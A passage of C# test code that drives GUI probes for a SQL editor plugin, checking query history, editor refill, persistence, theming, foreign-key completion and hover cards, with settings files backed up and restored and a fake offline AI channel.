                            setBottom = btnUi.TranslatePoint(new System.Windows.Point(0, btnUi.RenderSize.Height), treeUi).Y;
                        });
                        check(tree != null && hp != null, "历史面板/树可反射", "hp=" + (hp != null));
                        check(histCount == 0 && emptyVisibleMark == 1, "空态开局", "count=" + histCount + " empty=" + emptyVisibleMark);
                        check(rowH > 100, "默认像素高生效", "rowH=" + rowH.ToString("0.#"));
                        check(hpTop > 60 && setTop > hpTop + 100, "分区位于树与页脚之间", "hpTop=" + hpTop.ToString("0.#") + " setTop=" + setTop.ToString("0.#"));
                        check(treeAH - setBottom <= 9.5, "页脚仍钉底", "gap=" + (treeAH - setBottom).ToString("0.#"));

                        // ② 注入三条（AI/失败/长 SQL）→ 列表刷新
                        var longSql = "SELECT " + new string('x', 260) + " AS very_long_column_name_here";
                        await main.Dispatcher.InvokeAsync(() =>
                        {
                            record("SELECT 'probe-ok' AS ok1", true, "srvH", "dbH", srcUser);
                            record("EXEC ai_generated_proc 1, 2", true, "srvH", "dbH", srcAi);
                            record(longSql, false, "srvH", "dbH", srcUser);
                        });
                        await Task.Delay(200);
                        pump();
                        await Task.Delay(200);
                        object e0 = null, e1 = null, e2 = null;
                        await main.Dispatcher.InvokeAsync(() =>
                        {
                            histCount = (int)paneProp(pane, "GuiTestHistoryCount").GetValue(pane);
                            e0 = paneMethod(hp, "GuiTestEntryAt").Invoke(hp, new object[] { 0 });
                            e1 = paneMethod(hp, "GuiTestEntryAt").Invoke(hp, new object[] { 1 });
                            e2 = paneMethod(hp, "GuiTestEntryAt").Invoke(hp, new object[] { 2 });
                        });
                        string s0 = e0 != null ? (string)entryType.GetProperty("Sql").GetValue(e0) : "";
                        string src1 = e1 != null ? entryType.GetProperty("Source").GetValue(e1).ToString() : "";
                        string st0 = e0 != null ? entryType.GetProperty("Status").GetValue(e0).ToString() : "";
                        string st2 = e2 != null ? entryType.GetProperty("Status").GetValue(e2).ToString() : "";
                        check(histCount == 3, "注入三条列表即刷", "count=" + histCount);
                        check(s0.Contains("very_long_column_name_here"), "新在前（长 SQL 条目）", "len=" + s0.Length);
                        check(src1 == "Ai", "AI 条目来源标记", "source=" + src1);
                        check(st0 == "Fail" && st2 == "Ok", "失败/成功条目状态标记", "st0=" + st0 + " st2=" + st2);
                        check(readText(histPath).Contains("ai_generated_proc"), "history.json 落盘含注入语句", "");

                        // ③ 回填编辑器（整替换）
                        await main.Dispatcher.InvokeAsync(() =>
                        {
                            var ed = paneProp(pane, "GuiTestEditor").GetValue(pane) as System.Windows.Controls.TextBox;
                            if (ed != null) ed.Text = "SELECT 'old'";
                            paneMethod(hp, "GuiTestInvokeApply").Invoke(hp, new[] { e1 });
                        });
                        string editorText = "";
                        await main.Dispatcher.InvokeAsync(() =>
                        {
                            var ed = paneProp(pane, "GuiTestEditor").GetValue(pane) as System.Windows.Controls.TextBox;
                            editorText = ed != null ? ed.Text : "";
                        });
                        check(editorText == "EXEC ai_generated_proc 1, 2", "回填=整替换编辑器", "text=[" + editorText + "]");

                        // ④ 删除与清空（含落盘）
                        long id0 = e0 != null ? (long)entryType.GetProperty("Id").GetValue(e0) : -1;
                        await main.Dispatcher.InvokeAsync(() => { svcType.GetMethod("Remove").Invoke(null, new object[] { id0 }); });
                        pump();
                        await main.Dispatcher.InvokeAsync(() => { histCount = (int)paneProp(pane, "GuiTestHistoryCount").GetValue(pane); });
                        check(histCount == 2, "删除即刷", "count=" + histCount);
                        await main.Dispatcher.InvokeAsync(() => { paneMethod(hp, "GuiTestInvokeClear").Invoke(hp, null); });
                        pump();
                        await Task.Delay(200);
                        await main.Dispatcher.InvokeAsync(() => { histCount = (int)paneProp(pane, "GuiTestHistoryCount").GetValue(pane); });
                        check(histCount == 0 && svcCount() == 0, "清空即刷且库空", "ui=" + histCount + " svc=" + svcCount());
                        check(!readText(histPath).Contains("ai_generated_proc"), "清空后 history.json 同步落盘", "");

                        // ⑤ 500 帽 UI 侧（临时 store 直灌 506 → 换入 → 注一条 → 帽 500）
                        object prevStore = null;
                        try
                        {
                            var bulkStore = System.Activator.CreateInstance(storeType, new object[] { Path.Combine(Path.GetTempPath(), "winagent-sqlhist-probe-" + Guid.NewGuid().ToString("N").Substring(0, 6) + ".json") });
                            var addMethod = storeType.GetMethod("Add");
                            for (int i = 1; i <= 505; i++)
                            {
                                var en = System.Activator.CreateInstance(entryType);
                                entryType.GetProperty("Sql").SetValue(en, "SELECT " + i);
                                entryType.GetProperty("ExecutedAtUtc").SetValue(en, DateTime.UtcNow);
                                addMethod.Invoke(bulkStore, new[] { en });
                            }
                            prevStore = svcType.GetMethod("SetStoreForTests", System.Reflection.BindingFlags.Static | System.Reflection.BindingFlags.NonPublic)
                                .Invoke(null, new[] { bulkStore });
                            await main.Dispatcher.InvokeAsync(() => { record("SELECT probeCap", true, "s", "d", srcUser); });
                            pump();
                            await main.Dispatcher.InvokeAsync(() => { histCount = (int)paneProp(pane, "GuiTestHistoryCount").GetValue(pane); });
                            check(histCount == 500, "500 帽 UI 侧滚动淘汰", "count=" + histCount);
                        }
                        finally
                        {
                            if (prevStore != null)
                                svcType.GetMethod("SetStoreForTests", System.Reflection.BindingFlags.Static | System.Reflection.BindingFlags.NonPublic)
                                    .Invoke(null, new[] { prevStore });
                        }

                        // ⑥ 折叠：页脚仍钉底＋落盘；展开＋改高→重开面板复原（重启等价）
                        await main.Dispatcher.InvokeAsync(() => { paneMethod(hp, "ToggleCollapsed").Invoke(hp, null); });
                        bool collapsedNow = false; double rowH2 = -1; double setTop2 = -1;
                        await main.Dispatcher.InvokeAsync(() =>
                        {
                            collapsedNow = (bool)paneProp(pane, "GuiTestHistoryCollapsed").GetValue(pane);
                            rowH2 = (double)paneProp(pane, "GuiTestHistoryRowHeight").GetValue(pane);
                            var settingsBtn = tree.GetType().GetProperty("SettingsButton",
                                System.Reflection.BindingFlags.Instance | System.Reflection.BindingFlags.NonPublic).GetValue(tree);
                            setTop2 = ((System.Windows.UIElement)settingsBtn).TranslatePoint(new System.Windows.Point(0, 0), (System.Windows.UIElement)tree).Y;
                        });
                        check(collapsedNow && rowH2 == 0, "折叠=仅标题行", "collapsed=" + collapsedNow + " rowH=" + rowH2);
                        check(setTop2 > treeAH * 0.6 - 60, "折叠态页脚仍在下部", "setTop=" + setTop2.ToString("0.#") + " treeAH=" + treeAH.ToString("0.#"));
                        check(readText(setPath).Contains("\"historyCollapsed\":true"), "折叠态落盘 settings.json", "");
                        await main.Dispatcher.InvokeAsync(() =>
                        {
                            paneMethod(hp, "ToggleCollapsed").Invoke(hp, null);   // 展开
                            tree.GetType().GetMethod("ApplyHistoryLayout", System.Reflection.BindingFlags.Instance | System.Reflection.BindingFlags.NonPublic)
                                .Invoke(tree, new object[] { 150.0, false });
                        });
                        // 关闭重开 = 新 SqlPane 读 settings 复原（高度 150/展开）
                        await main.Dispatcher.InvokeAsync(() => main.GuiTestCloseSideTabByTitle("SQL"));
                        await Task.Delay(600);
                        await main.Dispatcher.InvokeAsync(() => main.GuiTestClickAddTabButton());
                        await Task.Delay(250);
                        await main.Dispatcher.InvokeAsync(() => main.GuiTestClickSideTabMenuItem("SQL"));
                        await Task.Delay(1000);
                        object pane2 = null;
                        double rowH3 = -1; bool collapsed3 = false;
                        await main.Dispatcher.InvokeAsync(() =>
                        {
                            main.UpdateLayout();
                            pane2 = main.GuiTestSideTabContentByTitle("SQL");
                            rowH3 = (double)paneProp(pane2, "GuiTestHistoryRowHeight").GetValue(pane2);
                            collapsed3 = (bool)paneProp(pane2, "GuiTestHistoryCollapsed").GetValue(pane2);
                        });
                        check(pane2 != null && !collapsed3 && Math.Abs(rowH3 - 150) < 1.0,
                            "重开面板恢复记忆高（重启等价）", "rowH=" + rowH3.ToString("0.#") + " collapsed=" + collapsed3);

                        // ⑦ 双开跨面板同刷（进程级服务共享）
                        await main.Dispatcher.InvokeAsync(() => main.GuiTestClickAddTabButton());
                        await Task.Delay(250);
                        await main.Dispatcher.InvokeAsync(() => main.GuiTestClickSideTabMenuItem("SQL"));
                        await Task.Delay(1000);
                        await main.Dispatcher.InvokeAsync(() => { record("SELECT 'cross-refresh'", true, "s", "d", srcUser); });
                        pump();
                        await Task.Delay(200);
                        int countPane1 = -1;
                        await main.Dispatcher.InvokeAsync(() => { countPane1 = (int)paneProp(pane2, "GuiTestHistoryCount").GetValue(pane2); });
                        check(countPane1 == 1, "第二面板执行后第一面板同刷", "count=" + countPane1);

                        // ⑧ 暗色主题不破（令牌换新→面板重建行）＋PNG 亮/暗
                        if (pngDir != null)
                        {
                            try
                            {
                                Directory.CreateDirectory(pngDir);
                                main.GuiTestSaveWindowPng(Path.Combine(pngDir, "sqlhistory-window-light.png"));
                            }
                            catch { }
                        }
                        var themeType = asm.GetType("WinAgent.Sql.Plugin.SqlTheme");
                        await main.Dispatcher.InvokeAsync(() =>
                        {
                            themeType.GetMethod("Apply").Invoke(null, new object[] { true, null, null, null });
                            paneMethod(pane2, "ApplyTheme")?.Invoke(pane2, new object[] { true });
                            main.UpdateLayout();
                        });
                        int darkCount = -1;
                        await main.Dispatcher.InvokeAsync(() => { darkCount = (int)paneProp(pane2, "GuiTestHistoryCount").GetValue(pane2); });
                        check(darkCount == 1, "暗色切换列表不丢", "count=" + darkCount);
                        if (pngDir != null)
                        {
                            try { main.GuiTestSaveWindowPng(Path.Combine(pngDir, "sqlhistory-window-dark.png")); } catch { }
                            await main.Dispatcher.InvokeAsync(() =>
                            {
                                themeType.GetMethod("Apply").Invoke(null, new object[] { false, null, null, null });
                                paneMethod(pane2, "ApplyTheme")?.Invoke(pane2, new object[] { false });
                                main.UpdateLayout();
                            });
                        }

                        // 收尾：关全部 SQL 页签
                        await main.Dispatcher.InvokeAsync(() => main.GuiTestCloseSideTabByTitle("SQL 2"));
                        await Task.Delay(300);
                        await main.Dispatcher.InvokeAsync(() => main.GuiTestCloseSideTabByTitle("SQL"));
                        await Task.Delay(300);
                        await main.Dispatcher.InvokeAsync(() => main.GuiTestCloseSideTabMenu());
                        await Task.Delay(150);
                    }
                    catch (Exception ex)
                    {
                        sb.AppendLine("[FAIL] exception " + ex);
                        fail.Add("exception");
                    }
                    string report = (fail.Count == 0 ? "RESULT=PASS" : "RESULT=FAIL")
                        + (fail.Count > 0 ? " failed=[" + string.Join(",", fail) + "]" : "")
                        + Environment.NewLine + sb;
                    File.WriteAllText(outFile, report, new System.Text.UTF8Encoding(true));
                    AppLogger.Info("[sqlhistoryprobe] " + report.Replace(Environment.NewLine, " | "));
                    exit = fail.Count == 0 ? 0 : 1;
                    await Task.Delay(200);
                    app.Dispatcher.InvokeShutdown();
                };
                main.WindowStartupLocation = System.Windows.WindowStartupLocation.Manual;
                main.Left = -20000;
                main.Top = 0;
                main.ShowInTaskbar = false;
                app.Run(main);
            }
            finally
            {
                try { ConversationStore.Shutdown(); } catch { }
                restoreFile(tabsPath, tabsBackup);
                restoreFile(histPath, histBackup);
                restoreFile(setPath, setBackup);
                AppLogger.Info("[sqlhistoryprobe] exit " + exit);
                Environment.Exit(exit);
            }
        }

        /// <summary>--sqlassistprobe：SQL 补全增强端到端探针（2026-11-07 F1-F7 方案 §5.2 A0-A7）。
        /// 三件套（tabs/history/settings）备份归一 + try/finally 全路径还原（同 --sqlhistoryprobe）。
        /// 真实 SQL 面板 + 反射灌种子（目录/列/FK/行数/使用频度），AI 走宿主侧 ILlmCompletionHost
        /// 假通道（零网络、固定回复）：A0 骨架、A1 FK JOIN 首项/落盘、A2 使用频度排序正反、
        /// A3 悬停（列卡/行数/亮暗 PNG）、A4 展开与 INSERT 列清单（含负例/单 undo）、
        /// A5 片段候选→停靠位全链、A6 检查/快速修复/负例、
        /// A7 AI 行内续写门控（唯一 AI 入口：关=零请求；开=懒创建+幽灵上屏；再关=销毁且真实键入不复活）。</summary>
        private static void RunSqlAssistProbe(string outFile, string pngDir)
        {
            InitCommon();
            if (Config.Agent.Plugins == null) Config.Agent.Plugins = new System.Collections.Generic.Dictionary<string, Core.Plugins.PluginStateRecord>();
            Config.Agent.Plugins["sql"] = new Core.Plugins.PluginStateRecord { State = Core.Plugins.PluginStates.Enabled };
            // 三件套备份归一（探针干净开局：空页签/空历史/全功能开且 AI 关）
            string dir = Path.Combine(Environment.GetFolderPath(Environment.SpecialFolder.ApplicationData), "WinAgent", "sqlpane");
            string tabsPath = Path.Combine(dir, "tabs.json");
            string histPath = Path.Combine(dir, "history.json");
            string setPath = Path.Combine(dir, "settings.json");
            string tabsBackup = null, histBackup = null, setBackup = null;
            Action<string, string> restoreFile = (path, backup) =>
            {
                try
                {
                    if (backup != null) File.WriteAllText(path, backup);
                    else if (File.Exists(path)) File.Delete(path);
                }
                catch { }
            };
            try
            {
                Directory.CreateDirectory(dir);
                if (File.Exists(tabsPath)) tabsBackup = File.ReadAllText(tabsPath);
                File.WriteAllText(tabsPath, "{\"Version\":1,\"Tabs\":[],\"Active\":0}");
                if (File.Exists(histPath)) histBackup = File.ReadAllText(histPath);
                File.WriteAllText(histPath, "{\"Version\":1,\"NextId\":1,\"Entries\":[]}");
                if (File.Exists(setPath)) setBackup = File.ReadAllText(setPath);
                File.WriteAllText(setPath,
                    "{\"aiSuggestions\":false,\"completionEnabled\":true,\"rankByUsage\":true," +
                    "\"hoverInfo\":true,\"snippetsEnabled\":true,\"lintEnabled\":true,\"lintStrict\":false," +
                    "\"ghostDisableThinking\":true,\"treeCollapsed\":false,\"treeWidth\":230," +
                    "\"historyCollapsed\":false,\"historyHeight\":180}");
            }
            catch { }
            var app = new System.Windows.Application { ShutdownMode = System.Windows.ShutdownMode.OnExplicitShutdown };
            app.DispatcherUnhandledException += (s, e) =>
            {
                try { File.WriteAllText(outFile, "ui exception: " + e.Exception); } catch { }
            };
            int exit = 2;
            try
            {
                MainWindow main;
                try { main = new MainWindow(Config); }
                catch (Exception ex)
                {
                    try { File.WriteAllText(outFile, "ctor exception: " + ex); } catch { }
                    exit = 2;
                    return;
                }
                main.Loaded += async (s, e) =>
                {
                    var sb = new System.Text.StringBuilder();
                    var fail = new List<string>();
                    Action<bool, string, string> check = (cond, name, detail) =>
                    {
                        sb.AppendLine((cond ? "[PASS] " : "[FAIL] ") + name + " " + detail);
                        if (!cond) fail.Add(name);
                    };
                    const System.Reflection.BindingFlags F = System.Reflection.BindingFlags.Instance
                        | System.Reflection.BindingFlags.Public | System.Reflection.BindingFlags.NonPublic;
                    const System.Reflection.BindingFlags SF = System.Reflection.BindingFlags.Static
                        | System.Reflection.BindingFlags.Public | System.Reflection.BindingFlags.NonPublic;
                    Func<object, string, object> get = (o, name) =>
                    {
                        if (o == null) return null;
                        var p = o.GetType().GetProperty(name, F);
                        if (p != null) return p.GetValue(o);
                        var f = o.GetType().GetField(name, F);
                        return f != null ? f.GetValue(o) : null;
                    };
                    Func<object, string, object[], object> call = (o, name, argv) =>
                    {
                        if (o == null) throw new MissingMemberException("null." + name);
                        var m = o.GetType().GetMethod(name, F);
                        if (m == null) throw new MissingMethodException(o.GetType().Name + "." + name);
                        return m.Invoke(o, argv);
                    };
                    Func<Type, object, string, object[], object> scall = (t, o, name, argv) =>
                    {
                        var m = t.GetMethod(name, SF);
                        if (m == null) throw new MissingMethodException(t.Name + "." + name);
                        return m.Invoke(o, argv);
                    };
                    Func<string, string> norm = t => (t ?? "").Replace("\r\n", "\n");
                    Func<string, string> oneLine = t => (t ?? "").Replace("\r\n", "\\n").Replace("\n", "\\n");
                    Func<Type, System.Collections.IList> newList = t =>
                        (System.Collections.IList)Activator.CreateInstance(typeof(List<>).MakeGenericType(t));
                    Action<object, string, object> setF = (o, n, v) =>
                    {
                        var f = o.GetType().GetField(n, F);
                        if (f == null) throw new MissingFieldException(o.GetType().Name + "." + n);
                        f.SetValue(o, v);
                    };
                    Action<object, string, object> setP = (o, n, v) => o.GetType().GetProperty(n, F).SetValue(o, v);
                    try
                    {
                        // 插件登记轮询（20s 上限）
                        bool registered = false;
                        for (int i = 0; i < 40; i++)
                        {
                            await main.Dispatcher.InvokeAsync(() => { registered = WinAgent.UI.SidePaneRegistry.Find("plugin:sql") != null; });
                            if (registered) break;
                            await Task.Delay(500);
                        }
                        check(registered, "SQL 插件已登记", "registered=" + registered);
                        await main.Dispatcher.InvokeAsync(() => { main.GuiTestApplyLayoutMode(false, true, true); main.UpdateLayout(); });
                        await Task.Delay(600);

                        // 开首张 SQL
                        await main.Dispatcher.InvokeAsync(() => main.GuiTestClickAddTabButton());
                        await Task.Delay(300);
                        await main.Dispatcher.InvokeAsync(() => main.GuiTestClickSideTabMenuItem("SQL"));
                        await Task.Delay(1000);
                        object pane = null;
                        await main.Dispatcher.InvokeAsync(() => { main.UpdateLayout(); pane = main.GuiTestSideTabContentByTitle("SQL"); });
                        check(pane != null, "SQL 页签已开", "pane=" + (pane != null ? pane.GetType().Name : "null"));
                        if (pane == null) throw new Exception("no pane");

                        // 插件类型反射面（种子/索引/主题/通道）
                        var asm = pane.GetType().Assembly;
                        var stateT = asm.GetType("WinAgent.Sql.Plugin.SqlPaneState");
                        var objT = asm.GetType("WinAgent.Sql.Plugin.CatalogObject");
                        var colT = asm.GetType("WinAgent.Sql.Plugin.SqlColumnMeta");
                        var fkPairT = asm.GetType("WinAgent.Sql.Plugin.SqlForeignKeyPair");
                        var fkT = asm.GetType("WinAgent.Sql.Plugin.SqlForeignKeyMeta");
                        var entryT = asm.GetType("WinAgent.Sql.Plugin.SqlHistoryEntry");
                        var srcT = asm.GetType("WinAgent.Sql.Plugin.SqlHistorySource");
                        var stT = asm.GetType("WinAgent.Sql.Plugin.SqlHistoryStatus");
                        var usageT = asm.GetType("WinAgent.Sql.Plugin.SqlUsageIndex");
                        var themeT = asm.GetType("WinAgent.Sql.Plugin.SqlTheme");
                        var wbT = asm.GetType("WinAgent.Sql.Plugin.SqlWorkbench");
                        check(stateT != null && objT != null && colT != null && fkT != null && usageT != null && wbT != null,
                            "插件类型可反射", "state=" + (stateT != null) + " usage=" + (usageT != null) + " wb=" + (wbT != null));

                        // 种子状态：srvA/MyDb + Employees/Orders/OrderArchives + 列 + 行数 + 外键
                        Func<bool, object> makeState = connected =>
                        {
                            var st = Activator.CreateInstance(stateT);
                            if (connected)
                                stateT.GetMethod("TestMarkConnected", F).Invoke(st, new object[] { "srvA", "MyDb", "sa", null });
                            var cat = stateT.GetProperty("Catalog", F).GetValue(st);
                            var objs = newList(objT);
                            foreach (var name in new[] { "Employees", "Orders", "OrderArchives", "WideTable" })
                            {
                                var o = Activator.CreateInstance(objT);
                                setF(o, "Kind", "table");
                                setF(o, "Schema", "dbo");
                                setF(o, "Name", name);
                                objs.Add(o);
                            }
                            cat.GetType().GetMethod("TestSeedObjects", F).Invoke(cat, new object[] { "MyDb", objs, false });
                            Action<string, string[][]> seedCols = (table, rows) =>
                            {
                                var cols = newList(colT);
                                foreach (var r in rows)
                                {
                                    var c = Activator.CreateInstance(colT);
                                    setF(c, "Name", r[0]);
                                    setF(c, "Type", r[1]);
                                    if (r.Length > 2 && r[2] == "pk") { setF(c, "Pk", true); setF(c, "Identity", true); }
                                    cols.Add(c);
                                }
                                cat.GetType().GetMethod("TestSeedColumns", F).Invoke(cat, new object[] { "MyDb", "dbo", table, cols });
                            };
                            seedCols("Employees", new[] { new[] { "EmpNo", "int", "pk" }, new[] { "EmpName", "nvarchar(50)" } });
                            seedCols("Orders", new[] { new[] { "OrderId", "int", "pk" }, new[] { "EmployeeId", "int" } });
                            var wideRows = new string[40][];   // 40 列：悬停卡片正文超过 320px 上限 → 必须可滚
                            for (int i = 1; i <= 40; i++) wideRows[i - 1] = new[] { "Col" + i.ToString("00"), "int" };
                            seedCols("WideTable", wideRows);
                            cat.GetType().GetMethod("TestSeedRowEstimate", F).Invoke(cat, new object[] { "MyDb", "dbo", "Employees", 1234L });
                            cat.GetType().GetMethod("TestSeedRowEstimate", F).Invoke(cat, new object[] { "MyDb", "dbo", "WideTable", 99L });
                            var fkList = newList(fkT);
                            var fk = Activator.CreateInstance(fkT);
                            setF(fk, "Name", "FK_Orders_Employees");
                            setF(fk, "Schema", "dbo");
                            setF(fk, "Table", "Orders");
                            setF(fk, "RefSchema", "dbo");
                            setF(fk, "RefTable", "Employees");
                            setF(fk, "OnDelete", "NO_ACTION");
                            setF(fk, "OnUpdate", "NO_ACTION");
                            var pair = Activator.CreateInstance(fkPairT);
                            setF(pair, "Column", "EmployeeId");
                            setF(pair, "RefColumn", "EmpNo");
                            ((System.Collections.IList)get(fk, "Pairs")).Add(pair);
                            fkList.Add(fk);
                            cat.GetType().GetMethod("TestSeedForeignKeys", F).Invoke(cat, new object[] { "MyDb", fkList, false });
                            return st;
                        };

                        // AI 假通道（宿主侧契约实现；零网络固定回复）——A7 装、收尾卸
                        var fake = new SqlAssistProbeFakeChannel { Reply = "SELECT 1" };
                        scall(wbT, null, "SetLlmChannel", new object[] { fake });

                        var editor = get(pane, "GuiTestEditor") as System.Windows.Controls.TextBox;
                        check(editor != null, "编辑器可反射", "editor=" + (editor != null));
                        if (editor == null) throw new Exception("no editor");
                        Action<string> setText = text =>
                        {
                            editor.Text = "";
                            editor.Text = text;
                            editor.CaretIndex = text.Length;
                            editor.UpdateLayout();
                        };
                        Func<string> edText = () => editor.Text ?? "";
                        // 弹窗内容位图（Popup 是独立 HWND，窗口截屏拍不到；直接渲染其 Child 供目检）
                        Action<object, string> savePopup = (popupObj, path) =>
                        {
                            try
                            {
                                var popup = popupObj as System.Windows.Controls.Primitives.Popup;
                                var child = popup != null ? popup.Child as System.Windows.UIElement : null;
                                if (child == null || pngDir == null) return;
                                Directory.CreateDirectory(Path.GetDirectoryName(path));
                                SavePng(RenderElement(child), path);
                            }
                            catch { }
                        };

                        // ── A0：面板骨架（补全开、页签在、AI 默认关）──
                        object seeded = makeState(true);
                        call(pane, "GuiTestRebindState", new object[] { seeded });
                        int tabCount = (int)get(pane, "GuiTestTabCount");
                        bool completionOn = (bool)get(pane, "GuiTestCompletionOn");
                        bool advisorOff = !(bool)get(pane, "GuiTestAdvisorActive");
                        check(tabCount >= 1 && completionOn, "A0 面板骨架/补全总闸", "tabs=" + tabCount + " completion=" + completionOn);
                        check(advisorOff, "A0 AI 默认关（无 advisor）", "advisorOff=" + advisorOff);

                        // ── A1：FK 驱动 JOIN 条件（ON 后强弹首项=外键条件；提交落盘）──
                        var joinSql = "SELECT *\nFROM dbo.Employees e\nJOIN dbo.Orders o ON ";
                        setText(joinSql);
                        call(pane, "GuiTestForceCompletion", null);
                        var firstA1 = (string)get(pane, "GuiTestCompletionFirstItem");
                        var rowA1 = (string)get(pane, "GuiTestCompletionFirstRow");
                        savePopup(get(get(pane, "_completion"), "_popup"), Path.Combine(pngDir ?? Path.GetTempPath(), "sqlassist-probe-completion.png"));
                        check(firstA1 == "e.EmpNo = o.EmployeeId", "A1 FK 连接条件置顶", "first=[" + firstA1 + "]");
                        check(rowA1.Contains("外键 · FK_Orders_Employees"), "A1 弹窗首行渲染（外键副标题）", "row=[" + rowA1 + "]");
                        var commitA1 = (string)call(pane, "GuiTestCommitCompletion", null);
                        check(commitA1 == "e.EmpNo = o.EmployeeId" && norm(edText()).EndsWith("ON e.EmpNo = o.EmployeeId"),
                            "A1 提交落盘编辑器", "commit=[" + commitA1 + "] text=[" + oneLine(edText()) + "]");

                        // ── A2：历史频度排序（有频度=长名前置；清零=回旧顺序）──
                        var entries = newList(entryT);
                        for (int i = 0; i < 3; i++)
                        {
                            var en = Activator.CreateInstance(entryT);
                            setP(en, "Sql", "SELECT * FROM dbo.OrderArchives");
                            setP(en, "ExecutedAtUtc", DateTime.UtcNow);
                            setP(en, "Status", Enum.Parse(stT, "Ok"));
                            setP(en, "Source", Enum.Parse(srcT, "User"));
                            setP(en, "Server", "srvA");
                            setP(en, "Database", "MyDb");
                            entries.Add(en);
                        }
                        var usage = usageT.GetProperty("Default", SF).GetValue(null);
                        usageT.GetMethod("LoadForTests", F).Invoke(usage, new object[] { entries });
                        setText("SELECT * FROM Ord");
                        call(pane, "GuiTestForceCompletion", null);
                        var firstA2 = (string)get(pane, "GuiTestCompletionFirstItem");
                        check(firstA2 == "OrderArchives", "A2 高频对象前置（长名压短名）", "first=[" + firstA2 + "]");
                        usageT.GetMethod("ResetForTests", F).Invoke(usage, null);
                        call(pane, "CloseCompletion", new object[] { "probe-a2b" });   // 重开=选中归零（Show 会保持旧选中）
                        call(pane, "GuiTestForceCompletion", null);
                        // 清零后关键字 ORDER 会按短名抢先（引擎既有口径）——闭环断言改为两对象相对序：
                        // 环遍历弹窗选中项（首项+逐个下移直到回绕），Orders 必须排在 OrderArchives 之前。
                        var a2Titles = new List<string>();
                        a2Titles.Add((string)get(pane, "GuiTestCompletionFirstItem"));
                        for (int i = 0; i < 16; i++)
                        {
                            call(pane, "GuiTestMoveCompletionSelection", new object[] { 1 });
                            var t = (string)get(pane, "GuiTestCompletionSelected");
                            if (t == a2Titles[0]) break;
                            a2Titles.Add(t);
                        }
                        int idxOrders = a2Titles.IndexOf("Orders");
                        int idxArchives = a2Titles.IndexOf("OrderArchives");
                        check(idxOrders >= 0 && idxArchives >= 0 && idxOrders < idxArchives,
                            "A2 无频度回旧顺序（Orders 先于 OrderArchives）",
                            "idxOrders=" + idxOrders + " idxArchives=" + idxArchives + " titles=[" + string.Join(",", a2Titles) + "]");
                        call(pane, "CloseCompletion", new object[] { "probe" });   // 不让弹窗干扰后续悬停/键入

                        // ── A3：编辑器悬停（列卡=类型/schema；表卡=行数估算；Esc 关；亮暗 PNG）──
                        var hoverSql = "SELECT EmpNo FROM dbo.Employees";
                        setText(hoverSql);
                        int empNoAt = hoverSql.IndexOf("EmpNo", StringComparison.Ordinal);
                        call(pane, "GuiTestFeedHover", new object[] { empNoAt + 2 });
                        int hoverPending = (int)get(pane, "GuiTestHoverPendingOffset");
                        call(pane, "GuiTestFlushHoverTimer", null);
                        bool hoverOpen = (bool)get(pane, "GuiTestHoverOpen");
                        var hoverTexts = (string)get(pane, "GuiTestHoverTexts");
                        check(hoverPending == empNoAt && hoverOpen
                            && hoverTexts.Contains("列 · dbo.Employees") && hoverTexts.Contains("类型 : int"),
                            "A3 列悬停卡片", "pending=" + hoverPending + " open=" + hoverOpen + " texts=[" + oneLine(hoverTexts) + "]");
                        call(pane, "GuiTestKey", new object[] { System.Windows.Input.Key.Escape, System.Windows.Input.ModifierKeys.None });
                        check(!(bool)get(pane, "GuiTestHoverOpen"), "A3 Esc 关卡片", "open=" + (bool)get(pane, "GuiTestHoverOpen"));
                        var tableSql = "SELECT * FROM dbo.Employees";
                        setText(tableSql);
                        int empAt = tableSql.IndexOf("Employees", StringComparison.Ordinal);
                        call(pane, "GuiTestShowHoverNow", new object[] { empAt + 2 });
                        var hoverLines = (List<string>)get(pane, "GuiTestHoverLines");
                        check(((bool)get(pane, "GuiTestHoverOpen")) && hoverLines.Contains("行数估算 : ~1,234"),
                            "A3 表悬停行数估算", "lines=[" + string.Join("|", hoverLines) + "]");
                        check(hoverLines.Contains("列（2） :")
                            && hoverLines.Contains("  EmpNo  int  PK · IDENTITY")
                            && hoverLines.Contains("  EmpName  nvarchar(50)"),
                            "A3 表悬停列清单（类型/主键/自增）", "lines=[" + string.Join("|", hoverLines) + "]");
                        var ordersSql = "SELECT * FROM dbo.Orders";
                        setText(ordersSql);
                        call(pane, "GuiTestShowHoverNow", new object[] { ordersSql.IndexOf("Orders", StringComparison.Ordinal) + 1 });
                        var orderLines = (List<string>)get(pane, "GuiTestHoverLines");
                        check(((bool)get(pane, "GuiTestHoverOpen")) && orderLines.Contains("外键 : 1 个")
                            && orderLines.Contains("  FK_Orders_Employees → dbo.Employees"),
                            "A3 表悬停外键", "lines=[" + string.Join("|", orderLines) + "]");
                        var orderKinds = (string)get(pane, "GuiTestHoverRowKinds");
                        check(orderKinds.Contains("Field") && orderKinds.Contains("Section")
                            && orderKinds.Contains("Column") && orderKinds.Contains("ForeignKey"),
                            "A3 表卡结构化排版行（字段/分区/列/外键）", "kinds=[" + orderKinds + "]");

                        // ── A3b：卡片可停留+滚轮（2026-11-07 用户二报「鼠标一移动窗体就消失，没法滚动看更多」）──
                        var wideSql = "SELECT * FROM dbo.WideTable";
                        setText(wideSql);
                        call(pane, "GuiTestShowHoverNow", new object[] { wideSql.IndexOf("WideTable", StringComparison.Ordinal) + 2 });
                        double hoverScrollable = 0;
                        for (int i = 0; i < 40 && hoverScrollable <= 0; i++)
                        {
                            hoverScrollable = (double)get(pane, "GuiTestHoverScrollableHeight");
                            if (hoverScrollable > 0) break;
                            await Task.Delay(50);
                        }
                        check(hoverScrollable > 0, "A3 长列卡片可滚", "scrollable=" + hoverScrollable);
                        double hoverMinW = (double)get(pane, "GuiTestHoverMinWidth");
                        double hoverCardW = (double)get(pane, "GuiTestHoverShellWidth");
                        double hoverBarW = (double)get(pane, "GuiTestHoverVerticalBarWidth");
                        check(hoverMinW >= 224 && hoverCardW >= 220 && Math.Abs(hoverBarW - 16) <= 0.5,
                            "A3 长表卡最小宽度/细滚动条", "min=" + hoverMinW + " width=" + hoverCardW + " bar=" + hoverBarW);
                        call(pane, "GuiTestFeedHover", new object[] { 0 });   // 移开词元（SELECT）
                        bool gracePending = (bool)get(pane, "GuiTestHoverClosePending");
                        bool graceStillOpen = (bool)get(pane, "GuiTestHoverOpen");
                        var hoverShell = (System.Windows.UIElement)get(get(pane, "_hoverPopup"), "_shell");
                        var mouseDev = System.Windows.Input.InputManager.Current.PrimaryMouseDevice;
                        hoverShell.RaiseEvent(new System.Windows.Input.MouseEventArgs(mouseDev, Environment.TickCount)
                        { RoutedEvent = System.Windows.UIElement.MouseEnterEvent });
                        bool graceCancelled = !(bool)get(pane, "GuiTestHoverClosePending");
